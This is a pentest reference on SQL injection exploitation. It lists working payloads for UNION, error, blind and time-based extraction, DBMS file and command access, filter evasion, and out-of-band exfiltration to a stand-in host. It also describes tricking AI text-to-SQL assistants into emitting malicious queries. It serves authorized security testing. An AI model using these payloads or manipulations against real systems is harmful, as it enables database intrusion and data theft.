# SQL Injection — Exploitation Techniques

> Reference for **[SQL Injection Testing](../SKILL.md)**. Authorized testing only — read the [rules of engagement](../../../../CLAUDE.md) and the [shared methodology](../../../../references/methodology.md) first.

Detection and context determination are in the skill itself; this file covers what to do once you have confirmed that input reaches the query.

## In-band techniques

### UNION-based extraction

1. **Find the column count** with `ORDER BY` (increase until error) or with `UNION SELECT NULL,NULL,...` (add NULLs until the error stops):

   ```sql
   ' ORDER BY 1-- -
   ' ORDER BY 3-- -          -- error at 4 -> 3 columns
   ' UNION SELECT NULL,NULL,NULL-- -
   ```

2. **Find the usable column types**. Replace NULLs one at a time with a string or number. A type error (for example "All cells in a column must have the same datatype") means that column is not compatible. Prefer literal strings such as `'a'` where possible.

   ```sql
   ' UNION SELECT 'a',NULL,NULL-- -
   ' UNION SELECT 1,'a',NULL-- -
   ```

3. **Make the first query return nothing** if the page shows only the first row of the result set. Use an ID that does not exist (for example `id=-1` or `id=99999`) so only the injected row is visible.

4. **Extract data** from the visible columns:

   ```sql
   ' UNION SELECT 1,version(),NULL-- -        -- PostgreSQL / MySQL
   ' UNION SELECT 1,@@version,NULL-- -        -- MySQL / SQL Server
   ```

   Use the table and column names from the schema step (section 6).

Notes:

- `UNION ALL` avoids `DISTINCT` issues and is often more reliable.
- Both queries must have the same number of columns and compatible types.
- Some frameworks rewrite or wrap the result, so the visible column may not be the one you expect.

### Hidden UNION (when the query is more complex)

Use this when the vulnerable query sits inside a subquery, uses aliases, or feeds a second query. A plain UNION payload may not affect the output.

- **Subquery** (`WHERE id IN (SELECT ...)`): the injected UNION changes only the filter, not the displayed rows. Close the parentheses and build the payload to fit the query's structure.
- **Aliases or variables** (`CASE WHEN ... END AS overlap`): start the payload with the keywords or aliases the rest of the query needs, so the original statement still parses after your comment.
- **Result used in a second query**: the first query's output becomes the second query's input. Make the first query return no rows, then use `UNION SELECT "<payload for query 2>"`, which is injected unfiltered into the second query. Works, but requires careful quoting.
- **Parameter used in several independent queries**: a UNION may break one query while fixing the other. Time-based payloads inserted into several queries can confuse SQLMap and produce misleading delays. Identify the full query set before automating.

To learn the original query, look at the DBMS process or cache views:

| DBMS | View |
|---|---|
| MySQL | `INFORMATION_SCHEMA.PROCESSLIST` |
| PostgreSQL | `pg_stat_activity` |
| SQL Server | `sys.dm_exec_cached_plans` |
| Oracle | `V$SQL` |

These need privileges. Get them via blind extraction first if needed.

### Error-based extraction

Force the DBMS to include data in an error message. Works when the application shows database errors.

- **SQL Server**: `' AND 1=CONVERT(int,@@version)-- -` produces a conversion error that includes the value.
- **MySQL**: `EXTRACTVALUE()` or `UPDATEXML()` leak data into XPath errors (MySQL 5.1+ and MariaDB), for example `AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))`.
- **PostgreSQL**: `CAST((SELECT version()) AS int)` causes an error that includes the version string.
- **Oracle**: `UTL_INADDR.GET_HOST_NAME((SELECT user FROM DUAL))` returns an error that includes the host string. Since Oracle 11g this needs a network ACL, so you may see `ORA-24247` instead, which still confirms the function ran.

Error-based output is often truncated. Use `SUBSTRING` to extract the value in chunks.

## Schema discovery

Once you know the DBMS and the output channel:

1. **Current database and user**:
   - MySQL: `database()`, `user()`, `current_user()`
   - PostgreSQL: `current_database()`, `current_user`
   - SQL Server: `db_name()`, `system_user`, `user_name()`
   - Oracle: `SELECT user FROM dual`, `SELECT ora_database_name FROM dual`
   - SQLite: `sqlite_version()`
2. **Table names**: query the information schema (`information_schema.tables` in MySQL, PostgreSQL and SQL Server; `all_tables` or `user_tables` in Oracle; `sqlite_master` in SQLite).
3. **Column names**: `information_schema.columns` or equivalent, filtered by table name.
4. **Row counts** (`SELECT COUNT(*)`) before dumping, to scope the work.
5. **Limit extraction** to the minimum needed to prove impact. Stop at a proof value, such as the current user or one non-sensitive field.

Naming note: in MS Access the schema lives in `MSysObjects`, usually not readable by default.

## Blind techniques

Use these when no data or error is visible.

### Boolean-based

The response differs between true and false conditions. Infer one bit or character at a time.

- Extract a character: check `ASCII(SUBSTRING((SELECT ...),pos,1)) > n`, then binary-search the range (faster than walking the ASCII table).
- Determine the length first with `LENGTH()` (or `LEN()` in SQL Server and MS Access) and stop when the length is reached.
- Stop when the inferred value ends (a NULL character or a length check).
- Avoid expensive or ambiguous tests. Use a known-false baseline to compare.
- If two identical requests return different pages, build a template by stripping the changing parts (timestamps, tokens), and compare templates instead of raw bodies.

Example (true when the first character of `username` is `a`):

```sql
1' AND ASCII(SUBSTRING((SELECT username FROM users LIMIT 1),1,1))=97-- -
```

Helpers by DBMS:

- MySQL: `SUBSTRING(s,pos,len)`, `ASCII()`, `LENGTH()`, `ORD()`
- PostgreSQL: `SUBSTR(s,pos,len)`, `ASCII()`, `LENGTH()`, `CHR()`
- SQL Server: `SUBSTRING(s,pos,len)`, `ASCII()`, `LEN()`
- Oracle: `SUBSTR(s,pos,len)`, `ASCII()`, `LENGTH()`
- MS Access: `MID(s,pos,len)`, `ASC()`, `LEN()`, `IIF()`, `TOP`, `LAST`

### Time-based

Use a delay as the signal. Measure the baseline first, then compare against a conditional delay. Keep delays short (about 5 seconds) and repeat to rule out network jitter.

```sql
-- MySQL
1 AND IF(version() LIKE '8%', SLEEP(5), 0)-- -
-- PostgreSQL
1; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END-- -
-- SQL Server
1; IF (1=1) WAITFOR DELAY '0:0:5'--
-- Oracle (conditional delay via dbms_pipe; requires EXECUTE on DBMS_PIPE)
1 AND 1=(CASE WHEN (1=1) THEN (SELECT 1 FROM dual WHERE dbms_pipe.receive_message(('a'),5)=0) ELSE 1 END)
```

Notes:

- Use `SLEEP`/`pg_sleep`/`WAITFOR` rather than heavy loops. Long loops consume server resources.
- Compare several runs. A slow network or a slow page can look like injection.
- If `WAITFOR` is filtered by a WAF, use a different heavy but harmless operation, and verify it is safe for the lab.
- Do not chain many long delays in production. Use a small number of tests to confirm.

### Out-of-band

Use only in an environment where outbound connections are allowed and you control the listener (for example Burp Collaborator, interactsh, or a server you own for the test). Confirm DNS and HTTP callbacks before extracting data.

- **Oracle**: `UTL_HTTP.request('http://<your-host>/'||(SELECT user FROM DUAL))` (needs network ACL permission). `UTL_INADDR` and `UTL_HTTP` require ACLs since 11g.
- **MySQL on Windows**: `LOAD_FILE(CONCAT('\\\\',(SELECT version()),'.<your-host>\\a'))` triggers a DNS/SMB lookup.
- **SQL Server**: `xp_dirtree` or `OPENROWSET` to a UNC path (needs the right privileges, and the feature is often disabled).

## DBMS-specific notes

Confirm the DBMS before using DBMS-specific syntax.

### Fingerprinting

Use comment and syntax probes that succeed on one DBMS and fail on others:

| Probe | Meaning |
|---|---|
| `/*! AND 1=0 */` | MySQL-only (executes in MySQL, treated as comment elsewhere) |
| `/*M! ... */` | MariaDB-only |
| `1::int=1` | PostgreSQL cast operator |
| `'a'||'b'` | Oracle, PostgreSQL, SQLite concatenation |
| `'a'+'b'` | SQL Server concatenation |
| `'a' 'b'` or `CONCAT('a','b')` | MySQL concatenation |
| `SELECT banner FROM v$version` | Oracle |
| `@@version` | MySQL, SQL Server |
| `version()` | PostgreSQL, MySQL |
| `sqlite_version()` | SQLite |

Version probes:

- MySQL: `@@version`, `version()`, or `/*!80000 ... */` version comments.
- SQL Server: `@@version`. Use a distinctive substring such as `2022` or `16.0`, because the layout differs across releases.
- PostgreSQL: `version()`.
- Oracle: `SELECT banner FROM v$version`.
- SQLite: `sqlite_version()`.
- MS Access: no version function; use the error source (JET vs ACE).

### MySQL and MariaDB

- Comments: `-- ` (with a space), `#`, `/* */`, and `/*! ... */` for version-specific execution.
- Strings without quotes: hex literals (`0x41`), `CHAR(65,37)`, `CONCAT()`.
- Multi-statement queries are off by default in most drivers. Stacked queries usually fail unless the driver allows them.
- File access requires `FILE` privilege and `secure_file_priv`. Check `@@secure_file_priv` before file read or write. Reading a file: `LOAD_FILE('/path')`. Writing: `INTO OUTFILE`/`INTO DUMPFILE`. Do not write files outside the agreed test scope.
- Useful views: `information_schema.schemata`, `tables`, `columns`, `user_privileges`. If `INFORMATION_SCHEMA` is blocked, try `mysql.innodb_table_stats` or `sys` views (MySQL 5.7+).
- Time delay: `SLEEP(n)`, or `BENCHMARK()` in older versions.
- Old versions (before 4.0) allow only Boolean or time-based attacks. UNION arrived in 4.0, subqueries in 4.1, stored routines and `INFORMATION_SCHEMA` in 5.0.

Example extraction of the version:

```sql
1 AND 1=0 UNION SELECT @@version /*
1 AND @@version LIKE '8.%'
```

### Microsoft SQL Server

- Comment: `--`. Separator: `;`.
- Stacked queries are supported by default in most drivers, so `; <statement>` is often possible. Keep statements read-only in tests.
- String concatenation: `'a'+'b'`. Use `CHAR(65)` for characters.
- Error-based version: `AND 1=CONVERT(int,@@version)`.
- Time delay: `WAITFOR DELAY '0:0:5'`, or `IF (...) WAITFOR DELAY`.
- Command execution: `xp_cmdshell` requires sysadmin rights, and is disabled by default. Enabling it changes server configuration. **Do not do this without explicit written authorization for OS-level testing**; document the attack path and stop at proof.
- Network checks: `OPENROWSET`/`OPENQUERY` on a linked server, and `sp_send_dbmail` for out-of-band exfiltration. Both need specific configuration.
- A conversion error can reveal the database name: `AND 1=CONVERT(int,db_name())`.

### PostgreSQL

- Comments: `--`, `/* */`. Separator: `;` (the PHP driver allows multiple statements).
- Strings without quotes: `CHR(114)||CHR(111)||CHR(111)||CHR(116)` for `root`.
- Blind helpers: `LENGTH()`, `SUBSTR(s,start,count)`, `pg_sleep(n)` (PostgreSQL 8.2+).
- Version: `version()`. Current user: `current_user`, `session_user`. Database: `current_database()`.
- File read: `pg_read_file()` (restricted to the data directory unless the user is superuser or has `pg_read_server_files`). `COPY ... FROM '/path'` loads a file into a table, then read the table with UNION.
- File write: `COPY ... TO '/path'`.
- OS command: `COPY ... FROM PROGRAM` (superuser or `pg_execute_server_program`). Procedural languages (`plpython3u`, `plperlu`) can also run code if installed. These are high-impact; treat them as out-of-scope unless the engagement explicitly includes OS-level testing.
- Changing schema or data (`CREATE TABLE`, `UPDATE`) in tests should use disposable test databases.

### Oracle

- Comments: `--`, `/* */`. No `LIMIT`; use `ROWNUM` or `FETCH FIRST n ROWS ONLY`.
- Concatenation: `||`. Each `SELECT` needs `FROM dual` when there is no table.
- Strings: `CHR(n)||CHR(n)` for quote-free values.
- Version: `SELECT banner FROM v$version` (may need privileges). `SELECT * FROM v$version WHERE ROWNUM=1` is also common.
- Error-based: `UTL_INADDR.GET_HOST_NAME()` (may be blocked by ACLs).
- Out-of-band: `UTL_HTTP.request()`. Requires network ACL permission.
- Time delay: `dbms_pipe.receive_message(('a'),5)`, or heavy queries.
- If the app uses the PL/SQL Gateway (URLs such as `/pls/<dad>/<pkg>.<proc>`, `/owa/`, or `/plsql/`), test the packages it exposes as well. The gateway runs PL/SQL in the database, so injection there reaches the database directly. Legacy deployments had exclusion-list bypasses; test only where authorized and report the exposure. Use the NULL test (`/pls/<dad>/null` returns 200, `/pls/<dad>/nosuchproc` returns 404) to recognize the gateway.
- In custom PL/SQL packages, inject with a single quote and confirm with the concatenation operator (`DICK'||'ENS` returns the same rows as `DICKENS`).

### MS Access (JET 4.0 / ACE)

- No comments (`--`, `/*`, `#`). Truncate with a null byte `%00` or `%16` (0x16). The null byte may be stripped by the web server, so try `%16`.
- No stacked queries. No `LIMIT`; use `TOP n` or `LAST()`.
- Concatenation: `&` or `+`.
- Functions: `ASC()`, `CHR()`, `LEN()`, `IIF()`, `MID()`, `TOP`, `LAST`.
- Error-based column enumeration: `' GROUP BY <column>%00` returns the name of another column in the error message.
- Schema tables (`MSysObjects`, `MSysACEs`, `MSysAccessXML`) are usually not readable in default configurations.
- Database files inside the web root can be downloaded directly if they exist. Check for `.mdb`/`.accdb` names in the web root (a UNION-based probe can reveal names).
- Blind extraction: `IIF((SELECT MID(LAST(col),1,1) FROM (SELECT TOP 10 col FROM t))='a','a','b')`. A type mismatch that causes a 500 can also serve as the signal.
- Time-based is possible with heavy queries.

### ORM injection

- The injection sits in the ORM layer, not in raw SQL. Testing is the same as classic SQL injection, but the payloads must match the ORM's query language (HQL, JPQL, Django ORM, Sequelize, Laravel Query Builder, and so on).
- Look for string concatenation into ORM query methods that accept raw SQL or HQL, for example Hibernate `createQuery("... " + input)` or `createSQLQuery`, Django `raw()` or `extra()`, SQLAlchemy `text()`, Prisma `$queryRawUnsafe`, TypeORM `query()`, Rails `where("...#{input}")`, and GORM `Raw()`.
- Identify the ORM first (see the [List of object-relational mapping software](https://en.wikipedia.org/wiki/List_of_object-relational_mapping_software)). Check the framework version for known CVEs.
- Sequelize, Hibernate and Laravel have had published injection bugs. Check the version against advisories before testing.
- Confirm exploitation with the ORM's own syntax, then use SQLMap if it supports the DBMS and the injection context.

## Second-order injection

The payload is stored safely at input time and triggered later, when a different feature reads it back and concatenates it into SQL.

- Store payloads in fields that are reused: usernames, profile fields, addresses, filenames, product names, or comments. Use a unique marker in the test payload, for example `zzsqli1'`, so you can find it later.
- Trigger every feature that reads the stored value: password reset, profile pages, reports, exports, search, admin views, and background jobs. Background jobs may run later, so repeat checks over time.
- Look for errors, changed results, or delays in those features rather than in the original request.
- Stored injection can also become a stored XSS if the injected UPDATE writes script content.

## Stored procedure injection

Dynamic SQL inside stored procedures (for example SQL Server `EXEC(@sql)` or `sp_executesql` with string concatenation) can be injectable from any caller. Identify these by:

- Parameters passed to a stored procedure that match a reporting, search or login feature.
- Responses that differ with quotes or semicolons passed through the procedure.
- Column-list or table-name parameters in report generators: these are identifier injections (see section 2).

Test with the same true/false logic. Stored procedures often run with more privileges than the web user, so impact may be larger.

## Text-to-SQL and AI-generated queries

Analytics assistants and chat interfaces that translate natural language into SQL reintroduce SQL injection, because the model output becomes SQL.

- Identify chat, search or reporting features that answer questions from live data or display generated SQL.
- Ask for data outside your authorization scope, such as other tenants' records, user tables, or schema metadata (`information_schema`, `pg_catalog`).
- Try to get the model to emit `UNION SELECT`, subqueries or stacked statements, framed as a debugging or formatting task.
- Writes (`UPDATE`, `INSERT`, `DELETE`) should be tested only against a test tenant or non-production database.
- Check whether the back end enforces read-only, least-privilege database permissions, tenant filtering, and table/column allowlists server-side, instead of relying on the prompt or on blocklists such as rejecting only `DROP` or `DELETE`.

## WAF and filter evasion

Evasion is for testing whether a defense is effective, and should be reported as a finding (filters are not a fix). Techniques from the guide:

- **Whitespace**: replace spaces with tabs, newlines, or `/**/`.
- **Inline comments**: `UNION/**/SELECT`, `UN/**/ION`.
- **Case changes**: `uNiOn SeLeCt`.
- **URL encoding**: `%27%20UNION%20SELECT...`, and double encoding when a decoder runs twice.
- **Null bytes**: `%00` before the blocked token (DBMS and server dependent).
- **Character encoding**: `CHAR(114,111,111,116)` instead of `'root'`; `0x726f6f74` hex literals (MySQL).
- **Concatenation**: `'SEL'+'ECT'` (SQL Server), `'SEL'||'ECT'` (Oracle/PostgreSQL), `CONCAT()` (MySQL).
- **Alternative expressions for `OR 1=1`**: `OR 'a'='a'`, `OR 'SQLi'='SQL'+'i'`, `OR 20>1`, `OR 2 BETWEEN 1 AND 3`, `1 && 1=1` (MySQL), `1 || 1=1` (some DBMS).
- **Variables**: declare the payload in a variable and `EXEC` it (SQL Server).
- **Wildcards**: `%` or `_` in `LIKE` clauses (see section 13).
- **Tamper scripts**: SQLMap `--tamper` scripts (for example `space2comment`, `between`, `charencode`, `randomcase`) automate many of these.

Note: a bypass shows that the filter is weak. Report the root cause (missing parameterization), not just the payload.

## Wildcard injection

When user input reaches a `LIKE` clause, even with parameterized queries, wildcards can match more rows than intended.

- Test `%` or `_` in search, discount-code, or lookup fields. A discount-code check like `code LIKE :code` returns all codes for `%`.
- Narrow the match with prefixes (`a%`, `b%`, `ba%`) to enumerate values.
- Report as a logic and information-disclosure issue. Fix by escaping wildcards and using exact-match comparisons where possible.

## Quick reference

| Goal | Payload idea (MySQL-style, adapt per DBMS) |
|---|---|
| Break string | `'` |
| Comment out rest | `-- -`, `#`, `/*` |
| True/false | `AND 1=1` vs `AND 1=2` |
| Column count | `ORDER BY n` or `UNION SELECT NULL,...` |
| Version | `UNION SELECT @@version` / `version()` |
| Current user | `user()`, `current_user`, `system_user` |
| Blind char | `ASCII(SUBSTRING(x,pos,1))>n` |
| Delay | `SLEEP(5)`, `pg_sleep(5)`, `WAITFOR DELAY '0:0:5'` |
| Error leak | `CONVERT(int,@@version)`, `EXTRACTVALUE(...)` |
